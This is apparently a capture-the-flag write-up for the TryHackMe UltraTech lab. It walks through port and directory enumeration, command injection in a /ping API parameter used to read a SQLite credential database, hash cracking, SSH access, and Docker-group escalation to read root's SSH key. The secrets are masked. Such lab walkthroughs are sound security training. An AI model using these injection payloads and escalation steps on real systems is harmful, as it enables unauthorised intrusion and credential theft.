# TryHackMe - UltraTech

* **Platform:** TryHackMe
* **Room:** UltraTech
* **Difficulty:** Medium
* **Tools Used:** Nmap, FFUF, cURL, sqlite3, John the Ripper, SSH, Docker


## TL;DR Summary

```txt
       Port Enumeration
              ↓
       Web Directory Enumeration
              ↓
       REST API Enumeration
              ↓
       Command Injection
              ↓
       SQLite Credential Database
              ↓
          SSH Access
              ↓
       Docker Group
              ↓
             Root
```

## Enumeration

Set the target IP:

```bash
export ip=10.10.10.10
```

Run a full Nmap scan:

```bash
nmap -sC -sV -p- $ip
21/tcp     open  ftp      vsftpd 3.0.3
22/tcp     open  ssh      OpenSSH 7.6p1 Ubuntu
8081/tcp   open  http     Node.js Express framework
31331/tcp  open  http     Apache httpd 2.4.29
```

The scan revealed FTP on port `21`, SSH on port `22`, a REST API on port `8081`, and an Apache web server on port `31331`.

Enumerate the web server on port `31331`:

```bash
ffuf -u http://$ip:31331/FUZZ -w /usr/share/wordlists/dirb/common.txt -mc 200,301,302
robots.txt
sitemap.html
partners.html
js/
```

Check the `robots.txt` file:

```bash
curl http://$ip:31331/robots.txt
Disallow: /whatever
Sitemap: /sitemap.html
```

The sitemap reveals additional pages, including a partners page containing a login form.

Check the JavaScript used by the login page:

```bash
curl http://$ip:31331/js/api.js
function checkAPIStatus() { ... /ping ... }
function authenticate() { ... /auth ... }
```

Enumerate the REST API on port `8081`:

```bash
ffuf -u http://$ip:8081/FUZZ -w /usr/share/wordlists/dirb/common.txt -mc 200,301,302
auth
ping
```

## Analysis

The JavaScript shows that the login page communicates with the REST API through the `/auth` and `/ping` routes.

Test the `/ping` endpoint:

```bash
curl "http://$ip:8081/ping?ip=$ip"
PING $ip ($ip): 56 data bytes
64 bytes from $ip: icmp_seq=0 ttl=64 time=0.045 ms
```

The `ip` parameter is passed to a system `ping` command. I tested whether another command could be executed through the same parameter.

Use command substitution to list files in the API directory:

```bash
curl "http://$ip:8081/ping?ip=$ip%60ls%60"
utech.db.sqlite
index.js
node_modules
package.json
```

The response confirms operating-system command injection. The API directory contains an SQLite database.

Read the SQLite database through the vulnerable parameter:

```bash
curl "http://$ip:8081/ping?ip=$ip%60cat%20utech.db.sqlite%60"
SQLite format 3
users
credentials
r00t
********************************
admin
********************************
```

Query the database through the command-injection point. This avoids treating the HTTP response as a local SQLite file.

```bash
curl "http://$ip:8081/ping?ip=$ip%60sqlite3%20utech.db.sqlite%20%27select%20username,password%20from%20users;%27%60"
r00t|********************************
admin|********************************
```

The database contains password hashes for the `r00t` and `admin` users.

## Exploitation

Save the hashes to a file and crack them with John the Ripper:

```bash
printf 'r00t:********************************
admin:********************************
' > hashes.txt
john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
 r00t : ********************************
 admin : ********************************
```

Test the recovered credentials against SSH:

```bash
ssh r00t@$ip
r00t@$ip's password: ********************************
r00t@ultratech:~$
```

Check the current user:

```bash
whoami
r00t
```

The `r00t` credentials provide shell access to the target.

## Privilege Escalation

Check whether the account is in the Docker group and whether a usable image is available:

```bash
id
groups
docker images
uid=1001(r00t) gid=1001(r00t) groups=1001(r00t),999(docker)
```

```bash
docker run -v /:/mnt --rm -it bash chroot /mnt /bin/bash
root@container:/# whoami
root

cd /root/.ssh
head -c 9 id_rsa
MII******
```

## Result

The notes document service enumeration, application findings and privileged execution. The final room objective is separate from the privilege result.

| Objective | Evidence status |
| --- | --- |
| Service identification | Documented in the scan and analysis |
| Application findings | Documented |
| Credential-related objective | Documented with sensitive values masked |
| Privileged execution | Documented in the displayed result |
| Final SSH-key-related question | Read the first 9 characters from `/root/.ssh/id_rsa` after the Docker mount |

The final objective is now reproducible: after mounting the host filesystem, read the first nine characters of `/root/.ssh/id_rsa` and submit that redacted answer to the room. No private-key bytes or recovered credentials are published here.

## What We Learned

* **Enumeration:** Full port scans can reveal services running on non-standard ports.
* **Command Injection:** Unsanitised parameters passed to system commands can provide operating-system command execution.
* **Credential Discovery:** SQLite databases may contain usernames and password hashes.
* **Docker Privileges:** Container permissions and access to the host filesystem must be assessed separately. Root inside a container does not automatically establish host-root access.
